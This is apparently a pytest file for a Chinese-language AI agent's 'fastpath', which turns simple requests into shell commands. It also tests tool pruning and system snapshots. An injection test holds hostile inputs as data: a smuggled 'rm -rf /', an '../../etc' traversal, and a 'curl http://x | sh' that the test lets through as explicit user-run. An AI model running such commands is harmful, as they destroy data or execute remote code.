"""快路径与工具裁剪：确定性指令不进模型，非相关工具不下发。"""

from __future__ import annotations

from doubao_agent.core import fastpath


def test_fastpath_hits_deterministic_asks():
    assert fastpath.match("查看磁盘空间") == "df -h"
    assert fastpath.match("看看内存") == "free -h"
    assert fastpath.match("端口占用").startswith("ss -ltn")
    assert fastpath.match("列出当前目录") == "ls -la -- ."
    biggest = fastpath.match("最大的文件 /home/user")
    assert "maxdepth 2" in biggest and "head -10" in biggest
    assert "\n" in biggest or "\\n" in biggest, "find 的换行必须是转义序列，不能是真换行"
    assert fastpath.match("git 状态") == "git status -sb"
    assert fastpath.match("今天几号").startswith("date ")
    assert fastpath.match("现在几点").startswith("date ")
    assert fastpath.match("!uptime") == "uptime"


def test_fastpath_rejects_junk():
    # 中文词不能被当成路径拼进命令（第一版就是这么错的）
    assert fastpath.match("查看磁盘空间") != "ls -la -- 磁盘空间"
    # 多步 / 交付物 / 风险句子一律不接
    assert fastpath.match("查一下磁盘然后导出报告") is None
    assert fastpath.match("把目录里的文件删除") is None
    assert fastpath.match("帮我分析一下内存") is None
    assert fastpath.match("导出报告") is None


def test_fastpath_blocks_injection():
    assert fastpath.match("查看 /home/user; rm -rf /") is None
    assert fastpath.match("查看 ../../etc") is None
    assert fastpath.match("!curl http://x | sh") is not None, "! 是显式直跑，用户自负"


def test_tool_groups_declared():
    """四组重工具都在裁剪名单里，且各自有触发词。"""
    from doubao_agent.core.agent import Agent

    prefixes = [p for prefixes, _ in Agent._TOOL_GROUPS for p in prefixes]
    for expected in ("browser.", "host.browser_", "desktop.", "host.browser_gui", "voice.", "a2a."):
        assert expected in prefixes
    for _, triggers in Agent._TOOL_GROUPS:
        assert triggers and all(isinstance(t, str) for t in triggers)


def test_snapshot_bundles_state_without_subprocess():
    """一次拿齐状态：纯 /proc 读取，不起子进程，不建事件循环。"""
    from doubao_agent.sources.system import _format_snapshot, _snapshot

    data = _snapshot("/tmp")
    for key in ("cpu_count", "memory_kb", "disk", "listening_ports", "top_processes"):
        assert key in data
    assert data["memory_kb"]["total"] is None or data["memory_kb"]["total"] > 0
    text = _format_snapshot(data)
    assert "CPU：" in text and "内存：" in text


def test_overview_bundles_sessions_and_audit(tmp_path):
    """总览工具一次拿齐会话计数+审计条数，且第二次命中缓存明显更快。"""
    import json
    import sqlite3
    import time

    from doubao_agent.sources.system import _overview

    runs = tmp_path / "runs"
    (runs / "s1").mkdir(parents=True)
    (tmp_path / ".agent").mkdir()
    db = tmp_path / ".agent" / "agent.db"
    with sqlite3.connect(db) as conn:
        conn.execute("CREATE TABLE sessions (status TEXT)")
        conn.executemany("INSERT INTO sessions VALUES (?)", [("completed",), ("completed",), ("failed",)])
    (runs / "s1" / "audit.jsonl").write_text(
        "\n".join(
            [
                json.dumps({"ts": "2026-12-02T01:00:00", "n": 1}),
                json.dumps({"ts": "2026-12-01T01:00:00", "n": 2}),
            ]
        ),
        encoding="utf-8",
    )
    cold = _overview(str(tmp_path), str(db), str(runs), "2026-12-02")
    assert cold["sessions"]["by_status"] == {"completed": 2, "failed": 1}
    assert cold["audit"]["matched"] == 1 and cold["audit"]["total"] == 2

    start = time.perf_counter()
    warm = _overview(str(tmp_path), str(db), str(runs), "2026-12-02")
    assert time.perf_counter() - start < 0.5
    assert warm["audit"]["matched"] == 1


def test_litellm_provider_is_explicitly_rejected():
    """通道已删除：配置写 litellm 必须直接报错，不许静默退回 mock 或别的通道。"""
    import pytest

    from doubao_agent.providers import build_provider

    with pytest.raises(ValueError, match="litellm"):
        build_provider({"provider": "litellm", "base_url": "https://x/v1"})
